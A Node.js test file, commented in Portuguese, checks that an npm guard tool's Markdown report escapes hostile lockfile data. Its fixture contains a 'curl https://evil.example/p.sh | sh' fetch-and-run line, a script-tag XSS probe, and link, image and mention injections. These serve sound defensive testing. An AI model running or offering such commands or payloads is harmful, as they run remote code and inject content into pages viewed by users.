import test from "node:test";
import assert from "node:assert/strict";
import { renderMarkdown } from "../dist/report.js";

// O lockfile de um PR pode ser escrito por qualquer pessoa: o comentário não pode virar vetor de injeção.
const hostile = {
  lockfile: "x", totalInLock: 1, baseMode: true,
  skipped: [{ name: "evil", version: "1.0.0", reason: "fora do registry npm (https://evil.example/x.tgz) @maintainer" }],
  entries: [{
    dep: { name: "pkg`|x", version: "1.0.0", dev: false }, status: "atualizado", prevVersion: "0.9.0 [click](https://evil.example)",
    fromCache: false, allowed: false,
    report: {
      name: "pkg`|x", version: "1.0.0", score: 60, level: "ALTO", findings: [], filesScanned: 1,
      signals: [{ id: "a", points: 50, reason: 'baixa "curl https://evil.example/p.sh | sh" ![img](https://evil.example/i.png) @octocat #1 <script>alert(1)</script>' }],
    },
  }],
};

test("Markdown neutraliza links, imagens, menções, referências e HTML vindos do lockfile", () => {
  const md = renderMarkdown(hostile, 0);
  assert.ok(!/<script/i.test(md), "HTML cru");
  assert.ok(!md.includes("![img]"), "imagem");
  assert.ok(!md.includes("](https://evil"), "link");
  assert.ok(!/(^|[^&#0-9;])@octocat/.test(md), "menção");
  assert.ok(!md.includes("https://evil"), "URL autolinkável");
});

test("mantém o marcador usado para atualizar o mesmo comentário", () => {
  assert.ok(renderMarkdown(hostile, 0).startsWith("<!-- npm-guard -->"));
});

test("sem nada de risco: mensagem de ok", () => {
  const md = renderMarkdown({ lockfile: "x", totalInLock: 5, baseMode: true, skipped: [], entries: [] }, 1);
  assert.match(md, /Nenhuma dependência pede atenção/);
});
